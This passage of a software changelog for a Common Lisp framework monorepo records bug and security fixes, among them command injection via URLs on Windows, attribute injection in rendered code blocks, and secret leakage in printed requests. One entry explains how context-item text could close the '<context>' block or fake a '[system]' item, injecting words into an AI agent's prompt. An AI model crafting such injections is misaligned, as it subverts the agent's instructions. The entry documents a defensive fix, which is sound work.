  on Windows. cmd reads the rest of its command line as a command of its own, and SBCL quotes
  an argument only when it holds a space or a double quote, so in a URL such as
  `http://127.0.0.1:8080/?a=1&b=2` the text after `&` ran as a second command. The URL now goes
  to ShellExecuteW through `aion/windows:shell-open`, with no command line. On macOS and Linux it
  was already one argument to `open` or `xdg-open`. On every platform the shell now refuses a
  URL that is not http or https, or that holds a character RFC 3986 does not allow, such as a
  space, `"`, `<`, `>`, `\`, `^`, `|`, `{`, `}` or the backtick, by signalling the new
  `hyperion/desktop:unsupported-browser-url` (reader `unsupported-browser-url-url`), whose report
  leaves the URL out. This is the rule `hades/open:open-url` uses. A browser that cannot be
  started is logged as a warning, and the server keeps running. `hyperion/desktop` now declares
  `aion/windows` on Windows, which it already loaded through `hyperion/sidecar`.

- **hyperion/server: `stop` called twice at the same time for a Hunchentoot or Woo server no
  longer leaves the port accepting** (#502). The second call terminated the server's thread again
  while the first call's shutdown was running. Under Hunchentoot that interrupted
  `hunchentoot:stop` before it set the acceptor's shutdown flag, and the listener thread went on
  accepting connections on the port with nothing left to stop it. `hyperion/dev:serve` with
  `:block t` did this every time it was stopped with `unwatch` from another thread, because it
  calls `unwatch` again when its wait ends; the second stop interrupted the first only when the
  two happened close together. Now only the first `stop` of a server ends its thread, and a later
  or concurrent `stop` waits for that to finish. The `:uv` server's `stop` is unchanged.

- **aion/schedule: `stop` no longer signals a `TYPE-ERROR` when its timeout runs out while it is
  waiting for runs to finish** (#882). Its drain loop checked that time was left, then read the
  clock again for the wait's timeout. When the deadline passed in between, the timeout was
  negative and `sb-thread:condition-wait` signalled a `TYPE-ERROR` instead of `stop` returning
  `:timed-out`. Windows CI hit it with 18 microseconds to spare. The time left is now never
  below zero. An app that caught `type-error` around `stop` can remove that handler.

- **hyperion: after SIGTERM, `serve-forever` stops accepting when the drain grace period ends,
  not up to two polls later** (#540). The `HYPERION_DRAIN_SECONDS` (`:drain-seconds`) grace
  period is now counted from when the signal arrived, and ends at its deadline. Before, it was
  counted from when `serve-forever`'s wait loop next checked for a stop, every
  `*shutdown-poll-interval*` (0.1 s), and ended on a later check, so the listener stayed open up
  to about 0.2 s longer than asked. A platform that stops routing to an instance after that
  many seconds could still have a connection accepted. The readiness path still starts
  answering 503 when the wait loop notices the signal.

- **hyperion-view: on macOS, a window taller or wider than the screen is shrunk to fit the
  screen's visible frame and centred in it** (#485). The visible frame leaves out the menu bar
  and the Dock. Before, `webview_set_size` centred the window but kept its size, so with
  `run-app`'s `:width` and `:height` larger than the screen, the bottom of the window opened
  off-screen. A window that fits is centred exactly between the Dock and the menu bar, where
  `[NSWindow center]` put it somewhat above the centre. `hyperion-view --report-placement` now
  works on macOS, and shows a window.

- **aion/http-client: a body of octets with a `multipart/` Content-Type reaches the server as
  given on Linux and macOS** (#828). This is a workaround placed once in the client, not a
  native way to send a header unchanged, because dexador offers none. Dexador's usocket backend
  takes any Content-Type starting with `multipart/` as its own job, builds the body itself from an
  alist with a boundary of its own, and failed on octets the caller had encoded with a TYPE-ERROR,
  reported as an `http-error`. For such a request the client now gives dexador the Content-Type
  with one leading space, which dexador's check does not match. HTTP does not count that space as
  part of the value (RFC 9110, section 5.5), so the server reads the type and boundary exactly;
  only the whitespace on the wire differs. On Windows, where dexador uses WinHTTP and already sent
  the octets as given, nothing changes. A string or alist body is left to dexador as before.
  `praxeon/image` drops the leading space it added itself for OpenAI's `/images/edits`; an app
  that added one for the same reason can drop it. A test sends such a body to a local server and
  compares what arrives, so a dexador update that checks the prefix another way fails it.

- **praxeon/web-page: a byte order mark decides a page's charset, and a `<meta>` naming UTF-16
  or UTF-32 means UTF-8** (#823), as browsers decide. A page that starts with the UTF-8 mark
  (EF BB BF) is read as UTF-8 even when its `Content-Type` names Latin-1, and FE FF or FF FE
  select UTF-16BE or UTF-16LE. The mark is no longer part of the page's text, so no U+FEFF
  leads it. A `<meta>` charset in which ASCII is not one byte per character, such as utf-16le
  or utf-32le, is read as UTF-8, because the tag could not have been found otherwise; a charset
  named in `Content-Type` keeps its meaning.

- **aion/http-client: a `request` prints without its secrets** (#844). It printed every slot, so a
  backtrace or a debugger that showed a request on the stack showed its headers, an
  `authorization` or `x-goog-api-key` value among them, and its body. It now prints its method,
  its URL with each query value and any user and password replaced by `<hidden>`, each header's
  name with its value replaced by `<hidden>`, and the body's size. Every header value is hidden,
  not only known ones. Code that read a request's printed form for its headers should read
  `request-headers` instead.

- **hermes: six corrections to the Telegram backend** (#788, follow-ups to #778).
  - A refusal whose `description` is not a string is reported with its class and the response
    body as detail. Before, it signalled a `type-error`.
  - `make-telegram-message` refuses an `@username` that ends with an underscore, as Telegram
    does.
  - `telegram-can-post` signals `telegram-chat-migrated` for a group that became a supergroup,
    as before; that is now documented and tested.
  - An error raised during the request whose report cannot be printed still arrives as a
    `delivery-failure`, whose detail names the error's type.
  - A serious condition that is not an error, such as a timeout, is signalled again unchanged
    after the request is unwound. Before, it propagated with the request, and so the token in
    its URL, in live frames, which hyperion's dev server prints for any serious condition.
  - The dev transport edits and deletes a result from the real Telegram backend instead of
    refusing it with `unsupported-message`.

- **hermes/blob: on the S3 store, `read-blob-range` with `:length 0` signals `blob-not-found`
  for a missing key** (#796), as the filesystem store does and as the docstring says. It returned
  an empty vector without asking the store; it now makes one HEAD request.

- **hermes/blob: on the S3 store, `read-blob-range` reads only the range when the store ignores
  `Range`** (#796). A store, or a proxy in front of it, that answers 200 with the whole object
  had its whole body read into memory and then cut down. The body is now read as a stream: the
  method skips to `:start`, reads `:length` bytes and closes the connection.

- **hermes/blob: `start-multipart-upload` refuses a content type that is empty or contains a
  control character** (#796), with `blob-upload-refused` reason `:bad-content-type`, before
  sending anything. This is the same check `upload-url` makes; a CR or LF in it would end up in a
  request header.

- **hermes/blob: on the S3 store, `blob-metadata` returns the checksum `put-blob` computed**
  (#810). `put-blob` now stores the SHA-256 as the object's `x-amz-meta-sha256`, which is where
  `blob-meta-checksum` is read from. Before, it was sent only as the payload hash, so
  `blob-metadata` returned NIL for the checksum of every blob on S3; `put-blob`'s own return value
  was always right. Objects stored before this change, and objects a client uploaded directly
  through `upload-url` or through a multipart upload started with `start-multipart-upload`, still
  report NIL, because their bytes never pass through hermes.

- **hermes/blob: on the S3 store, `list-multipart-parts` returns usable ETags from MinIO**. MinIO
  writes the quotes around an ETag in its XML as the numeric reference `&#34;`, and the S3
  store's XML reader decoded only the five named entities, so each ETag came back as
  `&#34;...&#34;`. Completing an upload with those ETags fails with 400, so resuming a multipart
  upload on MinIO did not work (#813). The reader now decodes numeric references (`&#34;`,
  `&#x22;`) in one pass, so an escaped reference such as `&amp;#34;` is decoded once, to
  `&#34;`. Only exact references are decoded: ASCII digits only, a lowercase `x` for hex, no
  sign, space or trailing characters, and not 0 or a surrogate code point, which XML does not
  allow. Anything else is kept as written, so a
  key that holds such text is listed as it is.

- **praxeon: `praxeon/conditions:value-shape` is exported** (follow-up to #760). It describes a
  value by its kind and length ("a string of 12 characters") without printing it, as the
  `unknown-tool-choice` detail does; it was the internal `%value-shape`.

- **hyperion/http: `form-param`, `form-params`, `query-param`, `query-params` and `form-alist`
  decode field names as well as values, with `+` as a space** (#715). A browser
  percent-encodes a field name when it submits a form, so a field named `en:who` arrives as
  `en%3Awho`, `items[0]` as `items%5B0%5D` and `a b` as `a+b`. Before this, those names were
  not decoded, so `(form-param body "en:who")` returned NIL and a handler read the field as
  not sent, with no error. An app that renamed its fields to avoid these characters can keep
  or undo that workaround. A name or value that does not decode, such as the truncated escape
  in `x%4=1`, is kept as it arrived instead of signalling `quri:url-decoding-error`, which a
  value already did before this change: a client could post such a body to make the CSRF
  check signal instead of answering 403. New `hyperion/http:form-urlencode` builds a
  urlencoded body from `(name . value)` pairs the way a browser does, for tests.

- **aion/schedule: `run-now` and `run-job` no longer start a second run when the run they
  waited for finished before they woke** (#723). A call that found a run of the same job still
  starting on this instance waited for it, as documented. If that run then started and
  finished before the waiting call took the scheduler's lock again, the call found the job
  free and started a second run. Now `run-now` returns `(values run-id :already-running)` with
  the id of the run it waited for, which may already have finished, and `run-job` returns
  NIL, as it does whenever another run holds the job. Either one tries to start a run itself
  only when the run it waited for did not start.

- **aion, elenchon, hyperion and mnemosyne: `scripts/setup.sh` and `scripts/setup.ps1` check
  that Coalton is at the commit `coalton.pin` names, and no longer clone it** (#751). Like
  praxeon's before #733, they ran `git clone --depth 1` on Coalton's latest commit when
  `~/common-lisp/coalton` was missing, and accepted any commit when it was present. All five
  frameworks' setup scripts now run the new `scripts/coalton-pin.sh` or
  `scripts/coalton-pin.ps1` at the monorepo root. It exits 0 when the checkout at `COALTON_DIR`
  (default `~/common-lisp/coalton`) is at the pinned commit, and otherwise names the checkout's
  commit (or "no commit") and the pinned one, says to run the root `scripts/setup.sh` or
  `scripts/setup.ps1`, and exits 1. It warns when the checkout's `origin` differs from the pin's
  `repo` line, as the root scripts do. The root setup scripts are now the only ones that clone
  Coalton.

- **praxeon: `praxeon/scripts/setup.sh` and `setup.ps1` check that Coalton is at the commit
  `coalton.pin` names, and no longer clone it** (#733). They ran `git clone --depth 1` on
  Coalton's latest commit when `~/common-lisp/coalton` was missing, and accepted any commit
  when it was present, so a machine set up through them could build against a Coalton the tree
  is not tested with. They now stop with an error naming the checkout's commit and the pinned
  one, and say to run the monorepo's `scripts/setup.sh` or `scripts/setup.ps1`, which clones
  Coalton and checks out the pinned commit. Both honour `COALTON_DIR`, as the root scripts do.

- **hyperion/dev: `watch` refuses to watch more files than `*watch-file-limit*` allows,
  100000 by default, and names the root that passed it** (#730). The watcher snapshots every
  file under its roots on every poll, and nothing limited that snapshot, so a root that was a
  very large tree, such as a home or temporary directory, filled the heap and ended in heap
  exhaustion with a backtrace that did not mention the watched path. `watch` now takes
  `:file-limit` (default `hyperion/dev:*watch-file-limit*`, `nil` for no limit), and past it
  signals `hyperion/dev:watch-too-large` (readers `watch-too-large-root`,
  `watch-too-large-count`, `watch-too-large-limit`) before the builder runs, so nothing is
  started, and a dev server that `watch` started earlier keeps running. It refuses rather than watching part of the tree, because a partial watch leaves some
  edits without a reload and gives no sign of which. If the roots grow past the limit while
  watching, the previous snapshot is kept and the condition is shown as the reload error, in the
  browser overlay, until they are back within it; an error it replaced, such as a Lisp file that
  still fails to compile, is shown again then. `hyperion/dev:serve` callers set the limit by
  binding `*watch-file-limit*`.

- **hyperion/session-db: `ensure-schema` and `make-db-store … :ensure t` create the table the
  store's `:table` names** (#638). They created `hyperion_sessions` whatever `:table` said, so a
  store made with another table name and `:ensure t` failed its first operation on a table that
  did not exist. `db-store-ddl` now builds the DDL under the store's table name, as
  `hyperion/auth-db` does since #378, and refuses a name that is not letters, digits and
  underscores. An app that made `hyperion_sessions` by hand because of this, while its store
  named another table, can drop it.

- **aion/schedule: `stop` starts no lease renewal when less than 50 ms of its timeout is left**
  (#728). A timed wait can return a little before its timeout, by a spurious wakeup or a coarse
  timer such as Windows' default one. `stop` then started a renewal with a few milliseconds left,
  which it could not wait for. That renewal kept using the store after `stop` returned, and the
  next `stop` had to wait for it.

- **praxeon/observe: on a store with transactions, a window's observations, its promotions and
  its progress are written in one transaction** (#529). When the progress write failed after
  the observations were written, the store held observations its progress did not cover, and
  after a stop, a restart or with a new observer the window was distilled again, so a model that
  worded its answer differently left a second copy. Now the failed progress write rolls the
  window's observations back, the attempt is retried, and the window is written once. Both
  stores in this tree have transactions; a store without them, such as one an app wrote itself,
  keeps the earlier behaviour, which the observe.lisp header describes. The window's embeddings
  are computed before the transaction takes the store's lock.
  - **A promotion that fails now loses the window's thread observations with it.** The
    transaction covers promotion, so when the app's `:promote` or `:promote-accept`, or the
    store's write of the promoted fact, signals, the window's thread observations are rolled
    back too, and the attempt is retried. Before, they stayed written and the next attempt only
    finished the promotion. A promotion callback that keeps signalling therefore leaves the
    window skipped with nothing in the thread, where before its thread observations were kept.

- **`aion/platform:shipped-image-p` is false inside `bin/cons`** (#703). `bin/cons` is one dumped
  file, so its runtime and core are the same file, and an app run under it (`cons test-app`, for
  example) read it as a shipped Linux build on every OS: `shipped-image-p` returned true and
  `shipped-image-directory` (and `hyperion/desktop:install-directory`) returned the tree's `bin/`.
  `bootstrap.lisp` now dumps `bin/cons` with `:development-runner t`, which puts
  `:ouranos-development-runner` on `*features*`, and `shipped-image-p` returns false while that
  feature is present. The new `aion/platform:development-runner-p` reports it, and
  `shipped-image-p` takes `:development-runner` to override it. `scripts/dump-image.lisp`'s
  `dump-executable` and `dump-core` take `:development-runner` and remove the feature for every
  other dump, so an app dumped from inside `bin/cons` still reads as shipped. Rebuild `bin/cons`
  (`sbcl --dynamic-space-size 4096 --script bootstrap.lisp`) to get the mark. An app that looks
  for its assets only in the source tree, because `shipped-image-p` was wrong under `cons`, can
  use `shipped-image-p` again.

- **`aion/http-client`: verified https requests work when the default libssl is OpenSSL 4**
  (#706). cl+ssl reads a certificate's names with `ASN1_STRING_data`, which OpenSSL 4 removed,
  so on a host whose default libcrypto is OpenSSL 4 every https request that verifies the
  server's host name failed: dexador's own requests, which call cl+ssl with `:verify` and
  `:hostname`, and those made with `:connect-address`. `aion/http-client` now points
  `cl+ssl::asn1-string-data` at `ASN1_STRING_get0_data`, which OpenSSL 1.1, 3 and 4 all have,
  in `aion/src/http-client/openssl.lisp`. The fix applies only in an image that loads
  `aion/http-client`; an image that uses dexador or cl+ssl without it is still affected. The
  patch is removed once the pinned cl+ssl contains cl-plus-ssl pull request 202, and this file
  will say so then.

- **hyperion/csrf: a protected form no longer shows a stray "T" after its hidden `_csrf`
  field** (#663). `token-field` returned `T`, and the `:form` deftag calls it inside the
  form's Spinneret body, which prints a body form's value, so every `post`, `put`, `patch`,
  `delete` or `hx-post` form rendered with a token read `<input type=hidden name=_csrf …>T`,
  visible on the page and read aloud by screen readers. `token-field` now returns no values.
  An app that calls `token-field` itself and read its return value, `T` when a field was
  written, now gets no value.

- **scripts/setup.ps1: moving to a new Coalton pin fetches it, instead of stopping** (#697).
  When the Coalton checkout did not contain the pinned commit yet, which is the usual state
  after `coalton.pin` changes, `git rev-parse` reported an unknown revision and Windows
  PowerShell treated that message as a terminating error, so `setup.ps1` exited 1 before it
  fetched. `setup.ps1 -Check` stopped the same way instead of reporting the pin as missing.
  Both now resolve the commit through `Resolve-GitCommit`, which returns nothing for a
  revision git cannot resolve. `scripts/setup.sh` was not affected.

- **praxeon/event: the list of events at the top of `praxeon/src/event.lisp` names every event
  praxeon emits** (#339). It left out eleven: `:usage`, `:tool-held`, `:tool-decided`,
  `:result-stored`, `:results-cleared`, `:context-trimmed`, `:context-overflow`, `:delegate`,
  `:workflow-start`, `:workflow-step` and `:workflow-end`. Each is now listed with its fields. A
  test fails when a praxeon source file emits an event type the list does not name, or the list
  names one nothing emits. No event changed.

- **praxeon/structured: `schema-recursion` no longer reads examples as references, and
  percent-decodes a reference's fragment** (#686). It found a `$ref` or `$anchor` anywhere in
  a schema, including inside `examples`, `default`, `const` and `enum`, whose values are data.
  A schema such as `{"type":"object","examples":[{"$ref":"#"}]}` was reported as recursive, so
  `generate-structured` on `meta` signalled `unsendable-schema` for a schema it could send. It
  now looks only in the parts of a schema that hold schemas. It also read a fragment such as
  `#/$defs/%6Eode` literally, so a schema that refers to itself that way was not reported as
  recursive: on `meta` it was sent, refused with HTTP 400, and signalled as
  `deliberation-failure` instead of `unsendable-schema`. The fragment is now percent-decoded
  before it is read as a JSON pointer or an anchor name.

- **mnemosyne/conn: `connection-open-p` reads a connection with no readable driver handle as
  closed** (#675). It used to read a connection as open when `dbi:connection-handle` returned
  NIL or signalled, so `hyperion`'s database session store, which calls it after a `db-error`,
  would have kept such a connection and used it again instead of replacing it. This case is not
  known to occur with today's drivers. A SQLite connection still reads as open, and a Postgres
  connection still reads its client-side state.

- **praxeon/conditions: `praxeon-error` keeps its `:detail` and prints it** (#505). Code
  throughout praxeon signals `praxeon-error` with `:detail` saying what went wrong, such as
  `make-observer`'s refusal of a bad `:step` or a `supersede` of an observation already
  superseded, but the condition had no slot, so the detail was dropped and the report read only
  "Condition PRAXEON-ERROR was signalled". It now has a `detail` slot, read with the new export
  `praxeon-error-detail`, and its report prints the type and the detail, for example
  `praxeon-error: :step must be a positive integer, not 0`. `praxeon/observe`'s
  `window-not-distilled` and `closing-not-saved` print their detail the same way.
  `deliberation-failure` keeps its own report, and `deliberation-failure-detail` reads the same
  slot. Every subclass is still a `praxeon-error`, so existing handlers catch the same conditions.

- **aion/libgit: `set-remote` also sets the remote's push URL, so a push goes to the new URL**
  (#641). For a remote that already existed, `set-remote` changed only `remote.<name>.url`.
  When the repository's git configuration also had `remote.<name>.pushurl`, `push-branch`
  went on sending commits, and the credential it was given, to that push URL. `set-remote` now
  sets `remote.<name>.pushurl` to the same URL, in the repository's own configuration, for new
  and existing remotes. A push URL set in the user's or the system's git configuration is
  overridden by it. Because the remote now has a push URL, a `url.<base>.pushInsteadOf` rule
  no longer rewrites its pushes; `url.<base>.insteadOf` still does. The two keys are written
  together under libgit2's configuration lock, so either both change or neither does. libgit2
  refuses to set `remote.<name>.url` or `remote.<name>.pushurl` when the repository's
  configuration has more than one value for it, or takes it from a file named by
  `include.path` or `includeIf`; `set-remote` then signals `git-error` and the configuration
  file is unchanged.

- **aion/oauth: the default `call-with-refresh-lock` no longer keeps a mutex for every
  principal and connection for the life of the process** (#542). The method on `store`, which
  `refresh`, `finish-sign-in` and `disconnect` use unless a store overrides it, added an entry
  to a process-wide table the first time a principal and connection took the lock, and never
  removed it. It now counts the calls holding or waiting for each entry's mutex and removes the
  entry when none is left. Two calls for one principal and connection still never run at once.
  A store that overrides `call-with-refresh-lock` is not affected.

- **praxeon/memory-db: `recall-similar` on Postgres returns as many observations as `:limit`
  asks for, when that many match, also when the HNSW index serves the query** (#482).
  pgvector's HNSW scan took the nearest `hnsw.ef_search` rows of the whole table (40 by
  default) and only then applied the subject, scope and supersession filter. Measured on
  pgvector 0.8.6: one subject with 20,050 current observations and `:limit 100` got 40; with the
  index used for a subject holding 50 of 20,051 rows, or 50 current observations beside 20,000
  superseded ones, it got none. `recall-similar` now runs its query with
  `hnsw.iterative_scan` set to `strict_order`, which needs pgvector 0.8 or later; on an older
  pgvector the query runs as before. An iterative scan still stops at `hnsw.max_scan_tuples` or
  its memory limit, so when the query returns fewer than `:limit` rows it runs again with
  `enable_indexscan` off and `enable_seqscan` and `enable_bitmapscan` on, which ranks every one
  of the subject's rows in scope. A subject with fewer than `:limit` observations in scope makes
  that second query on every similarity recall. Each setting is made for the store's own
  transaction, or for a savepoint inside the app's `conn:with-transaction`, and put back as it
  was afterwards, so the app's later queries in its transaction run with its own settings.
  `ensure-schema` also creates an index on `subject`, `<table>_subject_idx`, which that second
  query reads.

- **praxeon/observe: `observer-stuck-p` measures from the start of the current window attempt,
  not of the whole run** (#632). It compared the time with the start of the run, so a run that
  worked through several windows, or waited between retries, was reported stuck once its total
  time passed `:window-timeout`, even while the current model call was new, and `observe-turn`
  logged "memory observer stuck". Now each attempt, including a retry of a skipped window,
  records its start, and `observer-stuck-p` and that log line's `:seconds` measure from it.
  Between attempts, during the pause before a retry or the work between windows, the observer
  is not stuck.

- **praxeon/mcp: a task that asked for input is cancelled even when the cancel needs a
  sign-in** (#587). When `tasks/cancel` needed a sign-in and an observer of `:sign-in-required`
  signalled, or an app's handler of `authorization-required` exited, the task was never marked
  cancelled. Each later `poll-tasks` sent `tasks/cancel` again, told the app to sign in again,
  and stopped before the tasks due after it. The task is now marked `:cancelled` on the way out,
  and the next `poll-tasks` returns it with one `:task-finished`; `:task-input-refused` is not
  sent in that case. A store error while marking it is logged, and the app gets the condition
  that left the poll.
- **`build-desktop-app.lisp --update-source` refuses a URL with no host** (#588). The URL had
  only to start with `https://`, so `--update-source github=https://` was accepted, and it
  satisfied `--release`'s need for a source, giving a build that can never reach one. Now a URL
  is refused, and the build stops with exit code 2 naming the reason, when:
  - its host is empty, is longer than 253 characters, or is not a DNS name made of labels of 1
    to 63 letters, digits and dashes separated by single dots. A dotted IPv4 address is
    accepted; an IP address in brackets, such as `[::1]`, is not;
  - its port, when given, is not a number from 1 to 65535;
  - it has a query (`?`) or a fragment (`#`), which would have ended up in front of the `/` the
    build appends;
  - it contains a space, a control character or DEL anywhere. A percent-encoding such as `%00`
    is accepted and not decoded;
  - it carries credentials before an `@`, which would be built into the image. Such a URL is not
    printed in the refusal, only its kind, because the message goes to CI logs.
- **hyperion/update: an update can be applied when `*update-source*` is a list of sources**
  (#408). `fetch-manifest` already tried a list in order, but `fetch-artifact` had no method for
  one. So an app that set `*update-source*` to a list could report an update as available, and
  then fail with `NO-APPLICABLE-METHOD-ERROR` when the user applied it. `fetch-artifact` now
  tries the list in order, and passes over a source that cannot be reached, as `fetch-manifest`
  does.
- **klio: a fenced block's language could close the class attribute and add attributes to the
  page; now an invalid language renders with no class.** klio renders fenced blocks as
  `<pre class="LANG">`, and the info string after the opening fence reached that attribute with
  `<` and `>` escaped but not a double quote. `highlight-code-blocks` now keeps
  the class only when the language is made of letters, digits and `+ - _ . #`; any other block is
  written as plain `<pre><code>`, and is not highlighted. A block with a valid language, such as
  `lisp`, `python` or `c++`, is unchanged.
- **praxeon: after a means fails in the middle of a step, the agent's next turn starts**
  (#546). A step's calls are no longer left without results when a failure leaves the turn:
  `run-turn` writes a result for every call of the step before the failure goes on, and
  `act`'s restarts are still available to a handler. A call that finished keeps its result.
  The call whose means failed gets "the tool may have run; its outcome is unknown", outcome
  `:unknown`; a call whose `:tool-call` event failed before its means was applied gets "Not
  run: the turn ended before this call was run.", outcome `:not-run` (#553). A call to a
  means that is not registered, or that the permit does not allow, gets "Not run: no such
  tool is available." The calls after it, and a call the app's `:on-hold` function signalled
  while deciding, get "Not run: the turn ended before this call was run." Each gets a
  `:tool-result` event. This happens whenever the failure leaves the step, including when
  the app handles it with a `handler-case` around `run-turn`, and when the observer or the
  result store is what failed: the results are added to the history before their events are
  emitted and before they are stored. A call whose result was already known, or whose
  not-run text was already decided, keeps that text, or its stand-in when the store already
  offloaded it. Each call gets one `:tool-call` and one `:tool-result` event, even when the
  observer failed on one of them. A result is now kept in the agent's result store before
  its `:tool-result` event is emitted, so for an agent with a result store, `:result-stored`
  comes before `:tool-result` for the same call, where it used to come after. This holds for
  the results the cleanup writes too, and a result whose store was never tried, because an
  event before it failed, is stored by the cleanup. Before this, the next turn sent tool
  calls without results, which the providers refuse, and with #545 it signalled
  `held-turn-required` with no held turn to pass. A failure in the same step as a call held
  under `:on-hold :hold` wins: no held turn is returned, and the held call is written as not
  run with a `:tool-decided` event whose decision is `:turn-failed`. An approved call that
  fails inside `continue-turn` is written as may-have-run; an approved call after it gets
  the turn-ended text and `:turn-failed`, and a declined one keeps the declined text. **An
  app that edited `agent-history` after such a failure to let the next turn start, for
  example by removing the model's last message, should stop:** that edit now removes the
  step's results instead, and the next turn fails again.
- **praxeon: a context item's text cannot end the context block or pose as another item**
  (#527). `prompt:render-items` wrote each item's content verbatim between `<context>` and
  `</context>`, so a text containing `</context>` ended the block early, and what followed read
  as the user's own words. A line starting with `[note]` or `[system]` read as another item.
  This mattered once part 4 let an MCP server's resource become an item. `render-items` now
  writes the block's tags inside an item's text, in any letter case, with `&lt;`, taking their
  names from `*context-open*` and `*context-close*` when the block is rendered, so a tag an app
  sets is covered too; a tag not of the form `<name>` or `</name>` gets only the indentation.
  Every later line of the text is indented by two spaces, after LF, CR, CRLF, VT, FF, NEL, LS or
  PS, each written as one LF. A multi-line item's rendering changes for every app: its
  continuation lines are indented.

- **klio: `watch-site` no longer publishes a file read while it is being written.** A file saved
  in place is empty from the moment it is opened until the new text is written, and a poll that
  landed in that moment reloaded the empty file: the page was served with no title until the
  next poll. `watch-site` now reloads a change once two polls in a row have seen it, so an edit
  is served one `:interval` later than before. A write held open for longer than an interval can
  still be read while empty. (#534)
- **aion/http-client: `fetch-public` returns the body of a 4xx or 5xx response, and an empty
  response no longer fails** (#527). Over the pinned connection `fetch-public` uses, the
  connection was closed before the body of a non-2xx response was read. The body came back
  empty, and a response with no body at all, such as a 404, signalled
  `sb-int:closed-stream-error` instead of returning. An app that read an error's details from
  `fetch-public`'s response, or treated a closed-stream error from it as "not found", now gets
  the response itself. Windows is unaffected, because `fetch-public` does not pin a connection
  there.
- **aion/windows/com: a process that has started the STA apartment exits without waiting a
  minute.** The apartment thread waits in a foreign call SBCL cannot interrupt, so `sb-ext:exit`
  waited out the whole `sb-ext:*exit-timeout*` (60 s by default) for it, and a desktop app that
  had used COM looked hung for a minute after its window closed. `aion/windows/com` now puts
  `%stop-apartment-at-exit` on `sb-ext:*exit-hooks*`, which stops the apartment, waiting at most
  `*exit-stop-timeout*` (10 s) for its thread. An app that registered its own exit hook calling
  `stop-apartment` as a workaround can remove it; leaving it does no harm, because stopping a
  stopped apartment does nothing. (#484)
- **hyperion/server-uv: `:loops :auto` in a CPU-limited container on Linux follows the
  container's limit, not the host's cores** (#475). The count is now the smallest of the online
  CPUs, the CPUs in the process's affinity mask (`sched_getaffinity`), and the cgroup v2
  `cpu.max` quota over its period, rounded up, taking the tightest quota on the process's cgroup
  and its ancestors. A 1-vCPU container now runs one loop where it ran four. An app that set
  `HYPERION_LOOPS=1` to work around this no longer needs to. The "server-uv: listening" log
  line carries `:loops-from`: `sysconf`, `affinity` or `cgroup` for `:auto`, and otherwise
  `start-argument`, `setting`, `inline` or `platform`. macOS and Windows are unchanged.
- **hyperion/dev: a restart waits for its port, and no longer blames a sibling application.**
  When `reload!` restarted the server, the new server's port check ran 0.1 s after the old one
  was stopped, and failed if the old listener had not let go yet, with a message that sent the
  developer looking for another application on the port. The restart now retries the builder
  while it signals `hyperion/server:port-in-use`, for up to `hyperion/dev::*restart-port-wait*`
  (5 s). If the port still answers after that, it signals
  `hyperion/dev::restart-port-still-answering`, whose message says that this dev server's
  previous server, or code the reload ran, still holds the port, and gives any error from
  stopping the old server, which used to be discarded. (#492)
- **Desktop bundles carry mbedTLS when the app loads `aion/tls`** (#481). Before,
  `scripts/build-desktop-app.lisp` woke and carried only libuv, so a desktop app that used
  `aion/tls` shipped without the library and signalled `aion/tls:mbedtls-not-found` on the
  user's machine. The bundler now loads it from `vendor/mbedtls/lib/`, copies it beside the
  executable with its LICENSE under `LICENSES/`, and closes it before the dump. If the library
  is not built, the build stops and names `scripts/build-mbedtls.lisp`. The list of libraries
  the bundler carries is now `scripts/lazy-natives.lisp`.
- **hyperion-view on Windows opens the window centred in the work area of its monitor, and
  shrinks it to fit when it is larger.** It used to set only the size, so the window opened at
  Windows' cascade point, and on a 2560x1600 display at 150% scaling a 1280x860 window (1346
  physical pixels high with its frame, in a 1528-pixel work area) often opened partly below the
  work area. The size an app passes to `run-app` is unchanged; only a window that would not fit
  is made smaller. `hyperion-view --placement` prints the arithmetic for given numbers, and
  `hyperion-view --report-placement WIDTH HEIGHT` creates the window, places it, prints the
  rectangle Windows reports and exits; start it hidden. Rebuild
  `hyperion-view` (`hyperion/hyperion-view/build.ps1`) to get it. macOS already centred the
  window; Linux leaves placement to the window manager. (#485)
- **aion/pool: two jobs that call `stop-pool` at the same time both return, and a later
  `stop-pool` from outside the pool waits for every worker** (#520). With two or more workers,
  two jobs calling `stop-pool` at once used to wait for each other's worker and never returned;
  a call from a job now skips any worker whose own job is inside `stop-pool`. After a job had
  called `stop-pool`, a later call from outside returned at once, while that job's worker was
  still running the jobs queued behind it; it now joins every worker, so when it returns no job
  is running and none will start. `stop-pool`'s docstring now says that the calling job's
  worker runs the jobs queued behind it before it exits.
- **hyperion/markdown: with `:allow-html nil`, inline code, indented code, colourised fenced
  blocks and entities are escaped once** (#559). `render` escaped the whole source before 3bmd
  parsed it, and 3bmd escaped code again, so `(< a b)` in inline code reached the reader as
  `(&lt; a b)`, and the entity `&amp;` showed as the text `&amp;`. The safe mode now stands
  placeholder characters in for `<` and `>` while 3bmd parses, so raw HTML, HTML blocks and
  autolinks are still shown as text, and turns them back into `<` and `>` before printing, where
  3bmd escapes them once. `&` is left as written, so an entity renders as its character.
  `:allow-html t` is unchanged. In the safe mode, a fenced block's language that is not made of
  letters, digits and `+ - _ . #` is dropped, because some 3bmd renderers write it into a class
  attribute without escaping a double quote. The safe mode also turns off 3bmd's
  `*smart-quotes*`, `*generate-header-ids*` and `*render-code-spans*` for the call, because each
  makes 3bmd print text without escaping it; `:allow-html t` keeps an app's values. A fenced
  block under the `:pygments` or `:chroma` renderer is left for that program to escape. Every
  klio page changes the same way. An app that unescaped `render`'s output to work around this
  should stop.
- **praxeon/mcp: `get-prompt` and `read-resource` refuse malformed content with
  `request-failed`** (#569). `get-prompt` accepted a list of content blocks as a message's
  content, which every schema revision defines as one block, and accepted any object as a
  block, so `{"type":"text","text":42}` gave a message whose text was the integer 42. A message's
  content must now be one block of a known type (`text`, `image`, `audio`, `resource_link` or
  `resource`) with that type's required fields as strings; a session on protocol version
  2025-03-26, whose schema has no `resource_link`, refuses that type. `read-resource`, and so
  `add-resource`, accepted a content with neither a `text` nor a `blob`, which the schema
  requires, and showed it as `[no content]`; the reply now fails, and an earlier copy added with
  `add-resource` is kept.
- **hyperion/markdown: with `:allow-html nil`, `>` at the start of a line renders a block
  quote** (#574). Since #559 the safe mode hid every `>` from 3bmd, so `> quoted` rendered as a
  paragraph beginning with `&gt;`. A `>` with nothing before it on its line but spaces, tabs,
  other quote markers and list markers is now left for 3bmd to read, and renders a block quote
  where `:allow-html t` does: at the start of a line, in a nested quote, and inside a list item
  (`- > quoted`, `1. > quoted`, a continuation line `    > quoted`, and `> - > quoted`) (#584).
  3bmd does not treat an indented `>` as a quote in either mode, so `   > x` is still a
  paragraph. Raw HTML inside a quote is still shown as text,
